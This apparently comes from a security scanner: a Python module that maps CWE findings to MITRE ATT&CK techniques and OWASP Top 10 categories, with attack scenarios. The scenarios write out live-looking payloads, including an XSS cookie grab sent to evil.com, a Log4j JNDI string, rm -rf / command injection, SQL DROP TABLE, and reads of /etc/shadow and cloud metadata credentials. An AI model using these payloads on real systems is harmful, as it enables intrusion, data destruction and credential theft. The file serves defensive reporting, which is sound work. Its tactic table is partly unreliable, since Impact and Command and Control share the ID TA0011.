"""Threat intelligence mapping — MITRE ATT&CK and OWASP Top 10.

Maps security findings to:
- MITRE ATT&CK tactics and techniques (enterprise matrix)
- OWASP Top 10 (2025) categories
- Threat descriptions explaining real-world attack scenarios
"""

from __future__ import annotations

from dataclasses import dataclass, field
from enum import Enum
from typing import Optional


# ── MITRE ATT&CK Tactics ────────────────────────────────────────────────────

class AttackTactic(str, Enum):
    INITIAL_ACCESS = "TA0001"
    EXECUTION = "TA0002"
    PERSISTENCE = "TA0003"
    PRIVILEGE_ESCALATION = "TA0004"
    DEFENSE_EVASION = "TA0005"
    CREDENTIAL_ACCESS = "TA0006"
    DISCOVERY = "TA0007"
    LATERAL_MOVEMENT = "TA0008"
    COLLECTION = "TA0009"
    EXFILTRATION = "TA0010"
    IMPACT = "TA0011"
    COMMAND_AND_CONTROL = "TA0011"


TACTIC_NAMES: dict[str, str] = {
    "TA0001": "Initial Access",
    "TA0002": "Execution",
    "TA0003": "Persistence",
    "TA0004": "Privilege Escalation",
    "TA0005": "Defense Evasion",
    "TA0006": "Credential Access",
    "TA0007": "Discovery",
    "TA0008": "Lateral Movement",
    "TA0009": "Collection",
    "TA0010": "Exfiltration",
    "TA0011": "Impact",
}


# ── MITRE ATT&CK Techniques ─────────────────────────────────────────────────

@dataclass
class AttackTechnique:
    """A MITRE ATT&CK technique with metadata."""

    technique_id: str
    name: str
    tactic_ids: list[str]
    description: str = ""
    url: str = ""

    def __post_init__(self):
        if not self.url and self.technique_id:
            base = self.technique_id.replace(".", "/")
            self.url = f"https://attack.mitre.org/techniques/{base}/"

    @property
    def tactic_names(self) -> list[str]:
        return [TACTIC_NAMES.get(t, t) for t in self.tactic_ids]


ATTACK_TECHNIQUES: dict[str, AttackTechnique] = {
    "T1190": AttackTechnique(
        "T1190", "Exploit Public-Facing Application",
        ["TA0001"],
        "Adversaries may exploit vulnerabilities in internet-facing applications to gain initial access. "
        "SQL injection, command injection, and deserialization flaws are common entry points.",
    ),
    "T1059": AttackTechnique(
        "T1059", "Command and Scripting Interpreter",
        ["TA0002"],
        "Adversaries may abuse command and script interpreters to execute malicious code. "
        "OS command injection vulnerabilities enable this directly.",
    ),
    "T1059.006": AttackTechnique(
        "T1059.006", "Command and Scripting Interpreter: Python",
        ["TA0002"],
        "Python-specific code execution through eval(), exec(), or insecure deserialization.",
    ),
    "T1203": AttackTechnique(
        "T1203", "Exploitation for Client Execution",
        ["TA0002"],
        "Adversaries exploit software vulnerabilities in client applications. XSS enables "
        "execution of attacker-controlled scripts in victim browsers.",
    ),
    "T1552": AttackTechnique(
        "T1552", "Unsecured Credentials",
        ["TA0006"],
        "Adversaries may search compromised systems for insecurely stored credentials. "
        "Hardcoded passwords, API keys, and tokens in source code are primary targets.",
    ),
    "T1552.001": AttackTechnique(
        "T1552.001", "Unsecured Credentials: Credentials in Files",
        ["TA0006"],
        "Adversaries search local file systems for files containing credentials. "
        "Source code, config files, and dotfiles often contain hardcoded secrets.",
    ),
    "T1555": AttackTechnique(
        "T1555", "Credentials from Password Stores",
        ["TA0006"],
        "Weak cryptographic protection of stored credentials enables credential theft.",
    ),
    "T1040": AttackTechnique(
        "T1040", "Network Sniffing",
        ["TA0006", "TA0007"],
        "Weak or absent encryption during data transmission allows interception. "
        "Broken crypto and missing TLS enable network-level credential theft.",
    ),
    "T1557": AttackTechnique(
        "T1557", "Adversary-in-the-Middle",
        ["TA0006", "TA0009"],
        "Weak cryptography enables man-in-the-middle attacks that intercept "
        "and potentially modify data in transit.",
    ),
    "T1005": AttackTechnique(
        "T1005", "Data from Local System",
        ["TA0009"],
        "Path traversal vulnerabilities allow adversaries to read arbitrary files "
        "from the local system, including sensitive configuration and data files.",
    ),
    "T1565": AttackTechnique(
        "T1565", "Data Manipulation",
        ["TA0011"],
        "SQL injection and insecure deserialization enable adversaries to modify "
        "application data, potentially corrupting business logic and records.",
    ),
    "T1499": AttackTechnique(
        "T1499", "Endpoint Denial of Service",
        ["TA0011"],
        "Exploitable vulnerabilities like XML external entity (XXE) attacks or "
        "resource-intensive deserialization can cause application denial of service.",
    ),
    "T1071": AttackTechnique(
        "T1071", "Application Layer Protocol",
        ["TA0011"],
        "SSRF vulnerabilities allow adversaries to make requests from the server "
        "to internal services, bypassing network controls.",
    ),
    "T1195": AttackTechnique(
        "T1195", "Supply Chain Compromise",
        ["TA0001"],
        "Vulnerable dependencies introduce exploitable code into the application. "
        "Known CVEs in third-party libraries are a primary supply chain risk.",
    ),
    "T1195.002": AttackTechnique(
        "T1195.002", "Supply Chain Compromise: Software Supply Chain",
        ["TA0001"],
        "Compromised or vulnerable software packages in the dependency chain. "
        "SCA findings directly indicate supply chain exposure.",
    ),
    "T1078": AttackTechnique(
        "T1078", "Valid Accounts",
        ["TA0001", "TA0003", "TA0004", "TA0005"],
        "Hardcoded credentials and weak authentication enable adversaries to "
        "gain access using legitimate accounts, bypassing security controls.",
    ),
    "T1068": AttackTechnique(
        "T1068", "Exploitation for Privilege Escalation",
        ["TA0004"],
        "Code vulnerabilities (injection, deserialization) may enable privilege "
        "escalation if the application runs with elevated permissions.",
    ),
    "T1048": AttackTechnique(
        "T1048", "Exfiltration Over Alternative Protocol",
        ["TA0010"],
        "SSRF can be used to exfiltrate data through server-side requests "
        "to attacker-controlled endpoints.",
    ),
}


# ── OWASP Top 10 (2025) ────────────────────────────────────────────────────

@dataclass
class OwaspCategory:
    """An OWASP Top 10 (2025) category."""

    owasp_id: str
    name: str
    description: str
    url: str = ""

    def __post_init__(self):
        if not self.url:
            self.url = "https://owasp.org/Top10/2025/"


OWASP_TOP_10: dict[str, OwaspCategory] = {
    "A01:2025": OwaspCategory(
        "A01:2025", "Broken Access Control",
        "Restrictions on authenticated users are not properly enforced. "
        "Attackers exploit flaws to access unauthorized functions or data.",
        "https://owasp.org/Top10/2025/A01_2025-Broken_Access_Control/",
    ),
    "A02:2025": OwaspCategory(
        "A02:2025", "Security Misconfiguration",
        "Missing or ad hoc hardening, open cloud storage, misconfigured HTTP headers, "
        "verbose error messages, unnecessary features enabled, and default credentials.",
        "https://owasp.org/Top10/2025/A02_2025-Security_Misconfiguration/",
    ),
    "A03:2025": OwaspCategory(
        "A03:2025", "Software Supply Chain Failures",
        "Using components with known vulnerabilities or from untrusted sources. Includes "
        "vulnerable libraries, tampered packages, and compromised build pipelines.",
        "https://owasp.org/Top10/2025/A03_2025-Software_Supply_Chain_Failures/",
    ),
    "A04:2025": OwaspCategory(
        "A04:2025", "Cryptographic Failures",
        "Failures related to cryptography which often lead to sensitive data exposure. "
        "Includes weak algorithms, insufficient key lengths, and improper key management.",
        "https://owasp.org/Top10/2025/A04_2025-Cryptographic_Failures/",
    ),
    "A05:2025": OwaspCategory(
        "A05:2025", "Injection",
        "User-supplied data is not validated, filtered, or sanitized by the application. "
        "SQL, NoSQL, OS, LDAP, and other injection attacks are included.",
        "https://owasp.org/Top10/2025/A05_2025-Injection/",
    ),
    "A06:2025": OwaspCategory(
        "A06:2025", "Insecure Design",
        "Risks related to design and architectural flaws. Focuses on pre-code threat modeling "
        "and secure design patterns rather than implementation bugs.",
        "https://owasp.org/Top10/2025/A06_2025-Insecure_Design/",
    ),
    "A07:2025": OwaspCategory(
        "A07:2025", "Authentication Failures",
        "Weaknesses in authentication and session management including hardcoded credentials, "
        "weak passwords, missing MFA, and improper session handling.",
        "https://owasp.org/Top10/2025/A07_2025-Authentication_Failures/",
    ),
    "A08:2025": OwaspCategory(
        "A08:2025", "Software or Data Integrity Failures",
        "Code and infrastructure that does not protect against integrity violations. "
        "Includes insecure deserialization and untrusted CI/CD pipelines.",
        "https://owasp.org/Top10/2025/A08_2025-Software_or_Data_Integrity_Failures/",
    ),
    "A09:2025": OwaspCategory(
        "A09:2025", "Security Logging and Alerting Failures",
        "Insufficient logging, detection, monitoring, and active response. "
        "Attackers rely on lack of monitoring to achieve their goals without detection.",
        "https://owasp.org/Top10/2025/A09_2025-Security_Logging_and_Alerting_Failures/",
    ),
    "A10:2025": OwaspCategory(
        "A10:2025", "Mishandling of Exceptional Conditions",
        "Improper handling of errors, exceptions, and edge cases that leads to unexpected "
        "application behavior, information disclosure, or security control bypass.",
        "https://owasp.org/Top10/2025/A10_2025-Mishandling_of_Exceptional_Conditions/",
    ),
}


# ── Threat Profile ──────────────────────────────────────────────────────────

@dataclass
class ThreatProfile:
    """Complete threat intelligence for a finding."""

    attack_techniques: list[AttackTechnique] = field(default_factory=list)
    owasp_categories: list[OwaspCategory] = field(default_factory=list)
    threat_description: str = ""
    attack_scenario: str = ""
    risk_factors: list[str] = field(default_factory=list)

    def to_dict(self) -> dict:
        return {
            "mitre_attack": [
                {
                    "technique_id": t.technique_id,
                    "name": t.name,
                    "tactics": t.tactic_names,
                    "url": t.url,
                }
                for t in self.attack_techniques
            ],
            "owasp_top_10": [
                {
                    "id": o.owasp_id,
                    "name": o.name,
                    "url": o.url,
                }
                for o in self.owasp_categories
            ],
            "threat_description": self.threat_description,
            "attack_scenario": self.attack_scenario,
            "risk_factors": self.risk_factors,
        }


# ── CWE → ATT&CK + OWASP Mappings ──────────────────────────────────────────

CWE_THREAT_MAP: dict[str, dict] = {
    # SQL Injection
    "CWE-89": {
        "techniques": ["T1190", "T1565"],
        "owasp": ["A05:2025"],
        "threat": "SQL injection allows attackers to execute arbitrary database commands, potentially reading, modifying, or deleting all data.",
        "scenario": "An attacker submits a crafted username like `' OR 1=1; DROP TABLE users;--` through a login form. The unsanitized input executes directly against the database, exposing all user records and potentially destroying data.",
        "risk_factors": ["Data breach", "Data manipulation", "Authentication bypass", "Full database compromise"],
    },
    # XSS
    "CWE-79": {
        "techniques": ["T1203", "T1059"],
        "owasp": ["A05:2025"],
        "threat": "Cross-site scripting enables attackers to execute malicious scripts in victim browsers, stealing session tokens, credentials, or performing actions as the user.",
        "scenario": "An attacker injects `<script>document.location='https://evil.com/steal?c='+document.cookie</script>` into a comment field. When other users view the page, their session cookies are sent to the attacker, enabling account takeover.",
        "risk_factors": ["Session hijacking", "Account takeover", "Credential theft", "Phishing via trusted domain"],
    },
    # Command Injection
    "CWE-78": {
        "techniques": ["T1059", "T1190"],
        "owasp": ["A05:2025"],
        "threat": "OS command injection allows attackers to execute arbitrary system commands on the server, potentially gaining full control.",
        "scenario": "A file processing endpoint passes user input to a shell command: `os.system(f'convert {filename}')`. An attacker submits `; cat /etc/passwd; rm -rf /` as the filename, executing arbitrary commands as the application's user.",
        "risk_factors": ["Remote code execution", "Server compromise", "Data exfiltration", "Lateral movement"],
    },
    # Code Injection
    "CWE-94": {
        "techniques": ["T1059", "T1059.006", "T1190"],
        "owasp": ["A05:2025"],
        "threat": "Code injection allows attackers to inject and execute arbitrary code within the application runtime.",
        "scenario": "An application uses `eval()` on user-supplied input for a calculator feature. An attacker submits `__import__('os').system('whoami')` to execute system commands.",
        "risk_factors": ["Remote code execution", "Full application compromise", "Server takeover"],
    },
    # Weak Cryptography
    "CWE-327": {
        "techniques": ["T1040", "T1557"],
        "owasp": ["A04:2025"],
        "threat": "Weak cryptographic algorithms can be broken, exposing encrypted data. MD5 and SHA1 hashes can be reversed, and weak ciphers can be decrypted.",
        "scenario": "User passwords are stored as MD5 hashes. An attacker who gains database access uses rainbow tables or GPU-accelerated cracking to recover plaintext passwords within minutes, then uses them across other services.",
        "risk_factors": ["Credential exposure", "Data breach", "Regulatory non-compliance", "Mass password compromise"],
    },
    # Inadequate Encryption Strength
    "CWE-326": {
        "techniques": ["T1040", "T1557"],
        "owasp": ["A04:2025"],
        "threat": "Insufficient encryption key length makes brute-force attacks feasible.",
        "scenario": "Data encrypted with 64-bit DES keys can be brute-forced in hours on modern hardware, exposing all protected information.",
        "risk_factors": ["Data exposure", "Regulatory violation", "Brute-force feasibility"],
    },
    # Weak Hash
    "CWE-328": {
        "techniques": ["T1555"],
        "owasp": ["A04:2025"],
        "threat": "Weak hash functions allow password cracking and integrity verification bypass.",
        "scenario": "MD5-hashed passwords are cracked using precomputed rainbow tables in seconds.",
        "risk_factors": ["Password compromise", "Authentication bypass"],
    },
    # Hardcoded Credentials
    "CWE-798": {
        "techniques": ["T1552", "T1552.001", "T1078"],
        "owasp": ["A07:2025"],
        "threat": "Hardcoded credentials in source code are trivially discoverable and provide direct access to systems and services.",
        "scenario": "An API key hardcoded in a public GitHub repository is found by an automated scanner within minutes. The attacker uses it to access cloud resources, generate costs, and exfiltrate customer data.",
        "risk_factors": ["Unauthorized access", "Data breach", "Financial loss", "Supply chain compromise if in library"],
    },
    # Hardcoded Password
    "CWE-259": {
        "techniques": ["T1552", "T1078"],
        "owasp": ["A07:2025"],
        "threat": "Hardcoded passwords cannot be rotated without code changes and are visible to anyone with source access.",
        "scenario": "A database password embedded in application code is discovered by a contractor with repo access, who uses it to access production data months after their engagement ends.",
        "risk_factors": ["Unauthorized access", "Cannot rotate without deployment", "Insider threat"],
    },
    # Hardcoded Crypto Key
    "CWE-321": {
        "techniques": ["T1552", "T1040"],
        "owasp": ["A04:2025"],
        "threat": "Hardcoded encryption keys compromise all data encrypted with them and cannot be rotated.",
        "scenario": "An AES key hardcoded in a mobile app binary is extracted through reverse engineering, allowing decryption of all API communications.",
        "risk_factors": ["Encryption bypass", "Data exposure", "Key cannot be rotated"],
    },
    # Insecure Deserialization
    "CWE-502": {
        "techniques": ["T1190", "T1068", "T1059.006"],
        "owasp": ["A08:2025"],
        "threat": "Deserializing untrusted data can lead to remote code execution, denial of service, or authentication bypass.",
        "scenario": "An application uses Python pickle to deserialize user session data. An attacker crafts a malicious pickle payload that executes `os.system('reverse_shell')` when deserialized, establishing remote access to the server.",
        "risk_factors": ["Remote code execution", "Authentication bypass", "Denial of service", "Server compromise"],
    },
    # Path Traversal
    "CWE-22": {
        "techniques": ["T1005", "T1190"],
        "owasp": ["A01:2025"],
        "threat": "Path traversal allows attackers to read or write arbitrary files on the server, accessing sensitive data or overwriting critical files.",
        "scenario": "A file download endpoint accepts `../../etc/shadow` as a filename parameter, returning the system password file. The attacker then cracks password hashes for SSH access.",
        "risk_factors": ["Sensitive file exposure", "Configuration leak", "Credential theft", "Source code disclosure"],
    },
    # Improper Access Control
    "CWE-284": {
        "techniques": ["T1078", "T1068"],
        "owasp": ["A01:2025"],
        "threat": "Missing or broken access controls allow unauthorized users to access restricted resources or perform privileged operations.",
        "scenario": "An admin API endpoint lacks authentication checks. An attacker discovers `/api/admin/users` through directory enumeration and modifies user roles to grant themselves admin access.",
        "risk_factors": ["Privilege escalation", "Unauthorized data access", "Account takeover"],
    },
    # Improper Authentication
    "CWE-287": {
        "techniques": ["T1078"],
        "owasp": ["A07:2025"],
        "threat": "Broken authentication allows attackers to assume other users' identities, compromising credentials, tokens, or session management.",
        "scenario": "A weak session token generation algorithm produces predictable values. An attacker enumerates valid session IDs and hijacks active user sessions.",
        "risk_factors": ["Account takeover", "Identity theft", "Session hijacking"],
    },
    # Dependency Vulnerability
    "CWE-1395": {
        "techniques": ["T1195", "T1195.002", "T1190"],
        "owasp": ["A03:2025"],
        "threat": "Vulnerable dependencies introduce known exploitable flaws. Public exploit code is often available, making attacks trivial.",
        "scenario": "A web application uses a version of Log4j vulnerable to CVE-2021-44228. An attacker sends a crafted header `${jndi:ldap://evil.com/payload}` that triggers remote code execution, compromising the server within seconds.",
        "risk_factors": ["Known exploit available", "Automated exploitation", "Supply chain risk", "Patch lag exposure"],
    },
    # SSRF
    "CWE-918": {
        "techniques": ["T1071", "T1048", "T1190"],
        "owasp": ["A10:2025"],
        "threat": "SSRF allows attackers to make the server send requests to internal resources, accessing cloud metadata, internal APIs, and protected services.",
        "scenario": "An image proxy endpoint fetches `http://169.254.169.254/latest/meta-data/iam/security-credentials/` — the AWS metadata service — returning IAM credentials that grant full cloud account access.",
        "risk_factors": ["Cloud credential theft", "Internal network access", "Firewall bypass", "Data exfiltration"],
    },
    # XXE
    "CWE-611": {
        "techniques": ["T1190", "T1005", "T1499"],
        "owasp": ["A02:2025"],
        "threat": "XML External Entity injection allows attackers to read server files, perform SSRF, and cause denial of service.",
        "scenario": "A SOAP API parses XML without disabling external entities. An attacker submits `<!ENTITY xxe SYSTEM 'file:///etc/passwd'>` to read system files or `<!ENTITY xxe SYSTEM 'http://internal-server/'>` for SSRF.",
        "risk_factors": ["File disclosure", "SSRF", "Denial of service", "Port scanning"],
    },
    # Info Exposure in Logs
    "CWE-532": {
        "techniques": ["T1552", "T1005"],
        "owasp": ["A09:2025"],
        "threat": "Sensitive data written to log files can be accessed through log aggregation systems, backup files, or by anyone with log access.",
        "scenario": "An application logs full HTTP request bodies including passwords and credit card numbers. A developer accessing Splunk for debugging inadvertently has access to thousands of plaintext credentials.",
        "risk_factors": ["Credential exposure", "PII leak", "Regulatory violation", "Insider threat"],
    },
    # General Info Exposure
    "CWE-200": {
        "techniques": ["T1005", "T1552"],
        "owasp": ["A01:2025"],
        "threat": "Unintended exposure of sensitive information aids attackers in further exploitation.",
        "scenario": "Verbose error messages reveal database schema, internal paths, and framework versions, giving attackers a roadmap for targeted exploitation.",
        "risk_factors": ["Attack surface expansion", "Reconnaissance aid"],
    },
}

# ── Category-Level Threat Mappings ──────────────────────────────────────────

CATEGORY_THREAT_MAP: dict[str, dict] = {
    "sast": {
        "techniques": ["T1190"],
        "owasp": ["A05:2025"],
        "threat": "Code vulnerability detected by static analysis. Could be exploited if the code is reachable by an attacker.",
        "scenario": "A vulnerability in application code is exploited by an attacker who crafts malicious input targeting the specific flaw pattern.",
        "risk_factors": ["Depends on vulnerability type and reachability"],
    },
    "sca": {
        "techniques": ["T1195", "T1195.002"],
        "owasp": ["A03:2025"],
        "threat": "Known vulnerability in a third-party dependency. Public exploits may be available.",
        "scenario": "An attacker identifies the vulnerable library version through fingerprinting and uses a publicly available exploit to compromise the application.",
        "risk_factors": ["Known exploit availability", "Automated scanning by attackers", "Supply chain exposure"],
    },
    "secrets": {
        "techniques": ["T1552", "T1552.001", "T1078"],
        "owasp": ["A07:2025"],
        "threat": "Exposed secret in source code. If the repository is accessible (even internally), the credential is compromised.",
        "scenario": "An attacker with read access to the repository extracts the hardcoded secret and uses it to access the associated service or API.",
        "risk_factors": ["Immediate exploitation possible", "Cannot revoke without rotation", "Lateral movement risk"],
    },
    "iac": {
        "techniques": ["T1190", "T1078"],
        "owasp": ["A02:2025"],
        "threat": "Infrastructure misconfiguration creates attack surface. Publicly accessible resources, missing encryption, or overly permissive IAM policies.",
        "scenario": "An S3 bucket without encryption or with public access is discovered by automated scanning tools, exposing stored data to the internet.",
        "risk_factors": ["Data exposure", "Unauthorized access", "Compliance violation", "Attack surface expansion"],
    },
}
